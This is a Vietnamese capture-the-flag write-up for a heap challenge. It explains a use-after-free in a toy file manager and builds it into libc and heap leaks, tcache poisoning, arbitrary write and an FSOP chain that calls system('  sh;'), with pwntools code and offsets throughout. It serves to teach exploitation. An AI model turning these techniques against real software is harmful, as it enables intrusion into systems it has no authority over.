# HCMUS-CTF — pwn/simple file manager Write-up

## 1. Thông tin ban đầu

Challenge cung cấp binary `prob` và môi trường Docker. Kiểm tra nhanh:

```bash
file prob
```

Kết quả:

```txt
prob: ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped
```

Kiểm tra bảo vệ:

```bash
checksec --file prob
```

Kết quả:

```txt
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
Stripped:   No
```

Binary bật gần như đầy đủ các mitigation quan trọng:

| Mitigation   | Trạng thái | Ý nghĩa                              |
| ------------ | ---------: | ------------------------------------ |
| PIE          |    Enabled | Không có địa chỉ binary cố định      |
| Full RELRO   |    Enabled | Không overwrite GOT được             |
| Canary       |      Found | Không dễ stack overflow              |
| NX           |    Enabled | Không chạy shellcode trên stack/heap |
| Not stripped |         No | Có symbol, thuận lợi reverse         |

Vì binary **not stripped**, ta có thể xem symbol bằng `nm`:

```bash
nm prob
```

Các function đáng chú ý:

```txt
main
write_file
read_file
mkdir_op
cd_op
ls_dirs
get_long
xor_chksum
```

Chương trình là một file manager giả lập, có menu:

```txt
1. write   (write file)
2. read    (read file, removes)
3. mkdir   (create dir)
4. cd      (switch dir)
5. ls      (list dirs)
6. exit
```

Trong `main`, chương trình đọc lựa chọn bằng `get_long()` rồi switch theo số `1..6`; nhập chữ như `ls` sẽ làm `scanf` fail và chương trình gọi `die("bye")`. 

---

## 2. Reverse structure của chương trình

### 2.1. Global state

Từ decompile có hai biến global quan trọng:

```c
cwd
fs
```

Ý nghĩa:

* `fs[8]`: mảng tối đa 8 directory.
* `cwd`: current working directory index.

`cd_op()` kiểm tra slot directory có tồn tại không, nếu có thì set `cwd = slot`. 

---

### 2.2. Directory object

`mkdir_op()` cấp phát directory bằng:

```c
v3 = calloc(1, 0x90);
```

Sau đó đọc name bằng `scanf`, ép `v3[15] = 0`, rồi lưu vào `fs[slot]`. 

Từ cách `write_file()` truy cập file pointer:

```c
*(QWORD *)(dir + 8 * idx + 16) = file;
```

ta suy ra layout directory:

```c
struct dir {
    char name[16];        // offset 0x00
    void *files[16];      // offset 0x10
};
```

Tổng size:

```txt
0x10 + 16 * 8 = 0x90
```

---

### 2.3. File object

Trong `write_file()`:

```c
v7 = malloc(first_size + 24);
*(_QWORD *)(dir + 8 * idx + 16) = v7;

*(_DWORD *)v7 = 420;
v7[1] = total_size;
v7[2] = 0;
readn(v7 + 3, first_size);
```

Vì `420` decimal là `0644` octal, đây là mode file.

Layout file chunk đầu:

```c
struct file {
    uint32_t mode;       // offset 0x00, usually 0644
    uint32_t chksum;     // offset 0x04
    size_t size;         // offset 0x08
    void *next;          // offset 0x10
    char data[];         // offset 0x18
};
```

Nếu file lớn hơn `0x1000`, chương trình cấp phát thêm continuation chunks:

```c
cont = malloc(part_size + 8);
cont[0] = next;
readn(cont + 1, part_size);
```

Layout continuation chunk:

```c
struct cont {
    void *next;          // offset 0x00
    char data[];         // offset 0x08
};
```

`write_file()` luôn lưu file object mới vào `dir->files[idx]`. 

---

## 3. Tìm vulnerability

Function quan trọng nhất là `read_file()`.

Code logic:

```c
v3 = dir->files[idx];

printf("mode    : %o\n", v3->mode);
printf("chksum  : %08x\n", v3->chksum);
printf("size    : %zu\n", v3->size);
printf("data    : ");

writen(v3->data, first_size);

next = v3->next;
free(v3);

while (remaining) {
    writen(next->data, part_size);
    old = next;
    next = next->next;
    free(old);
}
```

Vấn đề là sau khi `free(v3)`, chương trình **không set `dir->files[idx] = NULL`**. Vì vậy slot file vẫn trỏ tới vùng heap đã free. Đây là dangling pointer / Use-After-Free. 

Tóm lại:

```c
free(file);
```

nhưng thiếu:

```c
dir->files[idx] = NULL;
```

Từ đó ta có thể:

1. Free một file.
2. Giữ lại pointer cũ trong directory.
3. Cấp phát object khác chồng lên vùng đó.
4. Dùng dangling pointer để đọc/free object mới theo layout file.

---

## 4. Ý tưởng exploit tổng quan

Mitigation mạnh nên không thể đi GOT overwrite hay stack overflow đơn giản. Ta cần dựng heap exploit.

Mục tiêu cuối cùng:

```txt
UAF → overlap file/dir → leak libc → leak heap → fake dir → tcache poisoning → arbitrary write → FSOP → system("sh")
```

Các primitive cần xây dựng:

| Primitive              | Cách lấy                                                               |
| ---------------------- | ---------------------------------------------------------------------- |
| UAF                    | `read_file()` free nhưng không clear pointer                           |
| Directory/file overlap | `mkdir()` cấp phát `0x90`, file size `0x78` cũng tạo chunk size `0xa0` |
| Libc leak              | `ls()` in directory name từ chunk có metadata libc                     |
| Heap leak              | safe-linking key trong freed tcache chunk                              |
| Fake directory         | overwrite `fs[1]` object thành controlled continuation chunk           |
| Arbitrary write        | tcache poisoning trên fake chunk                                       |
| Code execution         | FSOP qua fake `_IO_FILE`                                               |

---

## 5. Bước 1 — tạo overlap giữa file và directory

Ta cần một file chunk có cùng size class với directory.

Directory dùng:

```c
calloc(1, 0x90)
```

File với `size = 0x78` dùng:

```c
malloc(0x78 + 0x18) = malloc(0x90)
```

Với malloc alignment, request `0x90` tạo chunk size `0xa0`.

Vậy file size `0x78` và directory đều dùng cùng chunk size `0xa0`.

---

## 6. Debug sai lầm đầu tiên: vì sao bị double free?

Ban đầu thử:

```py
write_file(0, b"A"*0x78, 0x78)
read_file(0)

mkdir(1, b"B"*15)
read_file(0)
```

Kỳ vọng là `mkdir(1)` reuse chunk vừa free của file 0. Nhưng khi chạy thì crash:

```txt
free(): double free detected in tcache 2
```

Lý do: chunk file vừa free rơi vào tcache. Trong quá trình test, `calloc(0x90)` không lấy lại ngay chunk đó theo cách mình cần. Vì vậy `mkdir(1)` không overlap đúng object; `read_file(0)` vẫn đọc vùng tcache cũ như file, size bị rác, rồi dẫn tới double free.

Cách sửa: fill tcache trước, sau đó free victim để nó không vào tcache nữa.

---

## 7. Bước 2 — heap grooming đúng

Ta tạo 9 file size `0x78`:

```py
for i in range(9):
    write_file(i, bytes([0x41 + i]) * 0x78, 0x78)
```

Vai trò:

| Slot | Vai trò                                |
| ---: | -------------------------------------- |
| 0..6 | fill tcache bin `0xa0`                 |
|    7 | victim để overlap với directory        |
|    8 | guard, ngăn victim merge với top chunk |

Sau đó free slot `0..6`:

```py
for i in range(7):
    read_file(i)
```

Tcache bin `0xa0` đầy.

Free slot `7`:

```py
read_file(7)
```

Chunk slot 7 không đi vào tcache nữa, đồng thời không merge top vì có guard slot 8 phía sau.

Sau đó gọi:

```py
mkdir(1, b"AAAABBBB")
```

Lúc này `calloc(0x90)` reuse victim chunk slot 7 làm directory.

Ta chọn name đúng 8 byte:

```txt
AAAABBBB
```

Vì khi dangling file slot 7 đọc directory như file:

```txt
offset +0x00: mode
offset +0x04: chksum
offset +0x08: size
offset +0x10: next
```

Name 8 byte làm:

```txt
mode   = "AAAA"
chksum = "BBBB"
size   = 0
next   = 0
```

Do `calloc` zero phần còn lại nên size = 0. Vì vậy khi gọi:

```py
read_file(7)
```

nó sẽ free directory object thông qua dangling file pointer mà không in dữ liệu dài hay crash.

Ở đây ta đạt được trạng thái quan trọng:

```txt
fs[1] vẫn trỏ tới directory chunk đã bị free
```

Đây là UAF trên directory.

---

## 8. Bước 3 — leak libc bằng `ls`

Sau khi có `fs[1]` trỏ tới freed chunk, ta cần đưa chunk đó vào vị trí có metadata libc.

Trước hết drain tcache size `0xa0`:

```py
for i in range(7):
    write_file(i, b"T" * 0x78, 0x78)
```

Sau đó allocate một file lớn:

```py
write_file(1, b"C" * 0x1000 + b"D" * 0x88, 0x1088)
```

Với size `0x1088`:

* first file chunk chứa `0x1000` data;
* continuation chunk chứa `0x88` data;
* continuation request là `0x88 + 8 = 0x90`, tức chunk size `0xa0`.

Continuation chunk reuse đúng chunk directory cũ `fs[1]`.

Điểm quan trọng: continuation chunk ghi data từ `chunk + 8`, không ghi đè qword đầu chunk. Vì thế qword đầu vẫn giữ metadata allocator. Khi `ls_dirs()` in:

```c
printf("d  [%d] %s%s\n", idx, fs[idx], ...)
```

nó xem `fs[1]` như C-string và leak raw bytes từ đầu chunk. `ls_dirs()` thật sự in pointer directory bằng `%s`, nên nếu directory object bị biến thành heap metadata thì đây là info leak. 

Trong log thành công:

```txt
[+] libc leak = 0x7e966c319d70
[+] libc base = 0x7e966c100000
```

Ta tính:

```py
libc.address = libc_leak - 0x219d70
```

Offset `0x219d70` lấy từ libc trong Docker.

---

## 9. Debug sai lầm thứ hai: leak ra `0x1a4`

Có lúc `ls()` leak ra:

```txt
heap_key = 0x1a4
```

Đây là dấu hiệu sai.

`0x1a4` decimal là `420`, tức `0644`, chính là file mode. Nghĩa là ta đang leak header file bình thường, không phải heap/libc metadata.

Nguyên nhân là chunk victim bị reuse sai vị trí. Cách sửa là:

1. Thêm guard slot 8.
2. Drain tcache trước khi allocate file lớn.
3. Tính lại layout `A`.

Sau khi sửa, leak libc ra địa chỉ dạng:

```txt
0x7f....9d70
```

mới đúng.

---

## 10. Bước 4 — leak heap bằng safe-linking key

Sau libc leak, ta free file lớn:

```py
read_file(1)
```

Continuation chunk đang được `fs[1]` trỏ tới sẽ rơi vào tcache.

Trong glibc có safe-linking, freed tcache chunk lưu encoded fd:

```txt
fd_encoded = next ^ (chunk_addr >> 12)
```

Nếu `next = NULL`, qword đầu là:

```txt
chunk_addr >> 12
```

Gọi lại:

```py
out = ls()
raw = dir_raw(out, 1)
heap_key = u64(raw.ljust(8, b"\x00"))
heap_page = heap_key << 12
```

Ta thu được:

```txt
[+] heap_page = 0x555575020000
[+] A / fake dir chunk = 0x5555750207a0
```

Trong layout exploit, chunk fake directory là:

```py
A = heap_page + 0x7a0
```

Nếu output bị cắt do byte null khi `%s` in C-string, chỉ cần chạy lại.

---

## 11. Bước 5 — kiểm tra fake directory primitive

Ta reallocate chunk `A` làm continuation chunk, rồi ghi payload để biến nó thành fake directory.

Directory layout:

```txt
A + 0x00: name[16]
A + 0x10: files[0]
A + 0x18: files[1]
...
```

Continuation chunk lại ghi data từ:

```txt
A + 0x08
```

Vậy nếu payload ở continuation là:

```py
payload  = b"X" * 8
payload += p64(GUARD_FILE)
```

thì:

```txt
A + 0x10 = GUARD_FILE
```

tức:

```c
fake_dir->files[0] = GUARD_FILE;
```

Code test:

```py
GUARD_FILE = A + 0xa0

contA  = b"X" * 8
contA += p64(GUARD_FILE)
contA += b"Y" * (0x88 - len(contA))

write_file(5, b"I" * 0x1000 + contA, 0x1088)

cd(1)
out = read_file(0)
```

Kết quả:

```txt
mode    : 644
chksum  : 00000000
size    : 120
data    : IIIIIIIIIIIIIIIIIII...
```

Điều này chứng minh:

```txt
fs[1] → fake directory A
fake_dir->files[0] → controlled file object
```

Primitive fake directory đã hoạt động.

Lưu ý khi vào `p.interactive()`: prompt `$` vẫn là menu của chương trình, chưa phải shell. Muốn gọi `ls_dirs()` thì nhập `5`, không nhập chữ `ls`.

---

## 12. Bước 6 — từ fake directory tới tcache poisoning

Mục tiêu tiếp theo là arbitrary write.

Ta tạo fake chunk bên trong vùng fake directory:

```py
F = A + 0x10
```

Với chunk `F`, chunk header nằm ở:

```txt
F - 0x10 = A
```

Do đó:

```txt
A + 0x08 = fake size field của F
```

Ta forge:

```txt
A + 0x08 = 0x91
A + 0x10 = F        // fake_dir->files[0]
A + 0x18 = 0        // fake file size
A + 0x20 = 0        // fake next
```

Khi:

```py
cd(1)
read_file(0)
```

`read_file()` sẽ lấy `fake_dir->files[0]`, tức `F`, rồi `free(F)`.

Vì fake size hợp lệ là `0x91`, allocator chấp nhận đưa `F` vào tcache bin size `0x90`.

---

## 13. Bước 7 — arbitrary write primitive

Sau khi `F` nằm trong tcache, ta overwrite `F->fd` bằng safe-linking encoded pointer.

Công thức safe-linking:

```py
encoded = target ^ (F >> 12)
```

Vì `write_file()` ghi user data tại:

```txt
malloc_return + 0x18
```

nên muốn ghi vào `addr`, ta cần malloc trả về:

```py
target = addr - 0x18
```

Tức primitive có dạng:

```py
def arb_write(addr, data):
    target = addr - 0x18
    encoded = target ^ (F >> 12)

    # overwrite F->fd = encoded
    # malloc 1: lấy F
    # malloc 2: lấy target
    # write_file ghi data vào target + 0x18 == addr
```

Trong exploit cần giữ `A+8 = 0x91` qua các vòng, nếu không lần sau `free(F)` sẽ lỗi:

```txt
munmap_chunk(): invalid pointer
```

Đến đây ta có primitive:

```txt
arb_write(addr, data)
```

với constraint địa chỉ phù hợp alignment.

---

## 14. Vì sao không dùng `__free_hook`?

Môi trường Docker là glibc 2.35. Với glibc mới, các malloc/free hook kiểu cũ không còn là hướng ổn định để khai thác. Dù symbol có thể còn xuất hiện trong libc, overwrite hook không còn được gọi theo cách exploit truyền thống.

Vì vậy chọn hướng khác: **FSOP**.

---

## 15. Bước 8 — FSOP qua `_IO_2_1_stderr_->_chain`

Ta cần biến arbitrary write thành code execution.

Ý tưởng:

1. Tạo fake `_IO_FILE` trên heap.
2. Tạo fake wide data và fake wide vtable.
3. Link fake FILE vào chain của `stderr`.
4. Gọi option `6` để chương trình return.
5. Khi exit cleanup, glibc duyệt FILE chain và gọi function pointer trong fake vtable.
6. Function pointer được đặt thành `system`.
7. Đối số đầu tiên là fake FILE pointer, mà đầu fake FILE chứa chuỗi shell command.

Ta overwrite:

```txt
_IO_2_1_stderr_->_chain
```

thay vì `_IO_list_all`, vì địa chỉ `stderr + 0x68` phù hợp constraint alignment của primitive.

Các địa chỉ chính:

```py
IO_wfile_jumps = libc.address + 0x2160c0
stderr         = libc.address + 0x21a6a0
system_addr    = libc.sym["system"]
```

Đặt fake object trên heap:

```py
fake    = heap_page + 0x3008
wide    = fake + 0x200
wvtable = fake + 0x300
lock    = fake + 0x400
```

Grow heap trước để vùng này mapped:

```py
write_file(12, b"M" * 0x4000, 0x4000)
```

---

## 16. Fake FILE layout

Ở đầu fake FILE, đặt command:

```py
b"  sh;\x00\x00\x00"
```

Dùng `"  sh;"` thay vì `"sh"` vì byte đầu là whitespace `0x20`, vừa là command hợp lệ với shell, vừa tránh một số flag xấu trong `_flags`.

Các field quan trọng:

```py
arb_write(fake, flat_at(0x68, {
    0x00: b"  sh;\x00\x00\x00",
    0x20: 0,        # _IO_write_base
    0x28: 1,        # _IO_write_ptr > _IO_write_base
}))
```

Set `_lock`, `_wide_data`, `_mode`:

```py
arb_write(fake + 0x60, flat_at(0x68, {
    0x08: 0,        # _chain = NULL
    0x28: lock,     # _lock
    0x40: wide,     # _wide_data
    0x60: 0,        # _mode
}))
```

Set vtable:

```py
arb_write(fake + 0xc0, flat_at(0x68, {
    0x18: IO_wfile_jumps,
}))
```

---

## 17. Fake wide data và fake wide vtable

Set `_wide_vtable`:

```py
arb_write(wide + 0xc0, flat_at(0x68, {
    0x20: wvtable,
}))
```

Set function pointer trong fake wide vtable thành `system`:

```py
arb_write(wvtable + 0x60, flat_at(0x68, {
    0x08: system_addr,
}))
```

Cuối cùng link fake FILE vào stderr chain:

```py
arb_write(stderr + 0x68, p64(fake))
```

Trigger:

```py
menu(6)
p.interactive()
```

Option `6` làm `main()` return:

```c
case 6:
    puts("bye");
    return 0;
```

Sau đó glibc cleanup FILE structures, đi qua fake FILE và gọi function pointer đã bị điều khiển. 

---

## 18. Debug local: không dùng `LD_PRELOAD`

Ban đầu test local bằng:

```py
process(['./ld-linux-x86-64.so.2', './prob'], env={"LD_PRELOAD": "./libc.so.6"})
```

Cách này leak và heap exploit vẫn chạy, nhưng khi spawn shell, process `/bin/sh` con có thể inherit `LD_PRELOAD`, dẫn tới lỗi version libc.

Cách ổn hơn:

```py
process([
    "./ld-linux-x86-64.so.2",
    "--library-path", ".",
    "./prob"
])
```

Như vậy binary dùng đúng libc/ld trong folder, nhưng shell con không bị ép `LD_PRELOAD`.

---

## 19. Tóm tắt exploit flow cuối cùng

Pseudo-flow:

```py
# 1. setup root dir
mkdir(0, "root")
cd(0)

# 2. heap groom: create chunks 0..8
for i in range(9):
    write_file(i, "A"*0x78)

# 3. fill tcache and free victim
for i in range(7):
    read_file(i)

read_file(7)

# 4. overlap victim with dir1
mkdir(1, "AAAABBBB")

# 5. free dir1 through dangling file pointer
read_file(7)

# 6. drain tcache
for i in range(7):
    write_file(i, "T"*0x78)

# 7. allocate large file, continuation overlaps fs[1]
write_file(1, "C"*0x1000 + "D"*0x88)

# 8. ls leaks libc
libc_leak = leak_from_ls(1)
libc_base = libc_leak - 0x219d70

# 9. free large file, ls leaks heap safe-link key
read_file(1)
heap_page = leak_heap_key_from_ls(1) << 12
A = heap_page + 0x7a0

# 10. build fake dir
fake_dir = A

# 11. build fake chunk F = A + 0x10
# 12. tcache poison → arbitrary write
# 13. write fake FILE, wide data, wide vtable
# 14. overwrite stderr->_chain
# 15. exit → FSOP → system("  sh;")
```

---

## 20. Các lỗi gặp trong quá trình debug

### Lỗi 1: double free in tcache

Log:

```txt
free(): double free detected in tcache 2
```

Nguyên nhân:

* Chưa fill tcache.
* `mkdir()` không overlap đúng chunk mong muốn.
* `read_file()` đọc lại dangling file pointer cũ, size rác, rồi free lại chunk trong tcache.

Fix:

* Allocate 8/9 chunks size `0x78`.
* Free 7 chunk để fill tcache.
* Free victim sau khi tcache full.
* Thêm guard chunk để tránh merge top.

---

### Lỗi 2: leak ra `0x1a4`

Log:

```txt
heap_key = 0x1a4
```

Nguyên nhân:

* `0x1a4 == 420 == 0644`.
* Đang leak file mode, không phải heap metadata.
* Chunk overlap sai layout.

Fix:

* Drain tcache trước khi allocate large file.
* Thêm guard slot 8.
* Dùng layout mới:

```py
A = heap_page + 0x7a0
```

---

### Lỗi 3: `enoent` khi `cd(1); read_file(0)`

Log:

```txt
enoent
```

Nguyên nhân:

* Fake directory chưa set đúng `files[0]`.
* Payload offset sai.

Fix:

Vì continuation data bắt đầu tại `A+8`, muốn ghi `fake_dir->files[0]` tại `A+0x10` thì payload phải là:

```py
payload  = b"X"*8
payload += p64(target_file)
```

---

### Lỗi 4: nhập `ls` trong interactive thì chương trình thoát

Log:

```txt
$ ls
bye
```

Nguyên nhân:

* Prompt `$` là prompt menu của challenge, không phải shell.
* Chương trình dùng `scanf("%ld")`; nhập chữ làm scanf fail.

Fix:

* Trước khi shell thật spawn, dùng menu số.
* Muốn list directory thì nhập `5`.

---

## 21. Kết luận

Vulnerability chính của bài là dangling pointer trong `read_file()`: file được free nhưng pointer trong directory không bị clear. Từ UAF này, ta tạo overlap giữa file và directory do cùng size class `0xa0`. Sau khi điều khiển heap layout, ta dùng `ls()` làm info leak để lấy libc và heap address. Tiếp theo, fake directory cho phép trỏ file slot tới object tuỳ ý trên heap. Từ đó dựng fake chunk, tcache poisoning và arbitrary write.

Do glibc 2.35 không còn phù hợp với hướng malloc hook/free hook cũ, exploit cuối dùng FSOP: ghi fake `_IO_FILE`, fake wide data, fake wide vtable trên heap, overwrite `stderr->_chain`, rồi trigger cleanup bằng option exit để gọi `system("  sh;")`.